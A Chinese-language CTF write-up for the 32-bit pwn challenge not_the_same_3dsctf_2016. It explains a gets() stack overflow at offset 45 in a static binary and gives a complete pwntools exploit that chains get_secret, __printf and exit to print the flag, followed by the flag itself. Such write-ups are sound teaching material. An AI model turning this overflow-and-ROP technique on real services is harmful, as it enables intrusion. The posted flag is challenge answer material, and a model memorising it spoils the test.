---
title: 'not_the_same_3dsctf_2016 题解'
date: 2026-12-06 19:48:19
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 栈溢出
  - ret2text
  - ROP
  - i386
  - 静态链接
categories:
  - - CTF题解
    - Pwn
---

# not_the_same_3dsctf_2016 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | 3DSCTF 2016（not_the_same） |
| Arch | `i386-32-little` |
| RELRO | `Partial RELRO` |
| Stack（Canary） | `No canary found` |
| NX | `NX enabled` |
| PIE | `No PIE (0x8048000)` |
| Stripped | `No` |
| 链接方式 | **静态链接**（728KB） |
| libc | 不适用（静态） |
| 远端 | `60df3afe1ef003291fb551e3.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 思路

`main` 里 `char v4[45]` 加 `gets(v4)`，开局 `sub esp, 3Ch` **没有 `push ebp`**，buffer 后紧贴返回地址，偏移 **0x2D = 45**。cyclic 实测：EIP=0x6d616161，`cyclic_find` 回到 45。

`get_secret()` 做的是 `fopen("flag.txt")` → `fgets(&fl4g, 45, f)` → `fclose`。**它只把 flag 读进全局 `fl4g`（0x80eca2d），自己不打印**。这就是它和 get_started 的关键差别。

所以链条必须两段：先 `get_secret()` 填 `fl4g`，再 `__printf(&fl4g)` 把内容打出来，最后 `exit` 收尾。

## 0x02 利用

链条（i386 cdecl，参数直接摆栈上）：

```text
b'A' * 45 + p32(get_secret) + p32(__printf) + p32(exit) + p32(&fl4g)
```

main ret → get_secret；它返回时落到 `__printf`；`__printf` 的 format 参数正好是栈上紧随的 `&fl4g`；`__printf` 返回落到 `exit`。

静态 glibc 没有 `puts`/`printf` 这种符号名，实际是 `__printf`（0x804f0a0）、`__libc_write` 之类。`__printf` 已核实是栈传参，可以直接用。

三个坑：

- 偏移 45，无 frame pointer，别按 45+4 算。
- 静态二进制，`pwnkit init`/`chlibc` 不适用，手动套模板、arch 改 i386；输出函数要从 IDA 查真实符号名。
- stdout 全缓冲，用 `exit` 收尾。

另外，靶机一度 TCP 9999 超时（校园网出口），换热点后立刻正常，不是 exp 的问题。

## 0x03 EXP

```python
#!/bin/python
# _*_ coding: utf-8 _*_

from os import path

from pwn import *

context(arch='i386', os='linux')
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'
context.binary = './not_the_same'
e = ELF('./not_the_same')
# 静态链接，无 libc 依赖，pwnkit chlibc 不适用
try:
    libc = e.libc
except Exception:
    libc = None
host = "60df3afe1ef003291fb551e3.tcp-ctf2.dasctf.com"
port = 9999
if args['RE']:
    io = remote(host, port, ssl=bool(args['SSL']), sni=host)
else:
    io = process('./not_the_same')


def debug(gdbscript=''):
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)


def bp():
    if args.GDB:
        pause()


sa = lambda s, d: io.sendafter(s, d)
sla = lambda s, d: io.sendlineafter(s, d)
sl = lambda d: io.sendline(d)
sd = lambda d: io.send(d)
ru = lambda s: io.recvuntil(s)
rc = lambda n: io.recv(n)
rl = lambda: io.recvline()
ti = lambda: io.interactive()
lg = lambda s, v: log.info('\033[1;32m %s --> 0x%x \033[0m' % (s, v))


def main():
    OFFSET     = 0x2D        # 45：main 无 push ebp，buffer 后紧贴返回地址（cyclic 实测）
    GET_SECRET = 0x80489A0   # 把 flag 读进全局 fl4g（但不打印）
    PRINTF     = 0x804F0A0   # 静态 glibc 的 __printf（栈传参，已核实）
    FL4G       = 0x80ECA2D   # 全局变量 fl4g

    # get_secret() 填 fl4g → __printf(&fl4g) 打印 → exit 收尾并 flush
    payload = b'A' * OFFSET + p32(GET_SECRET) + p32(PRINTF) + p32(e.sym['exit']) + p32(FL4G)
    sl(payload)
    print(io.recvall(timeout=5).decode('latin-1', 'ignore'))


if __name__ == '__main__':
    main()
```

## 0x04 Flag

```
CTF2{d6aeaa31-e936-4e71-9e55-b5b0035cff69}
```
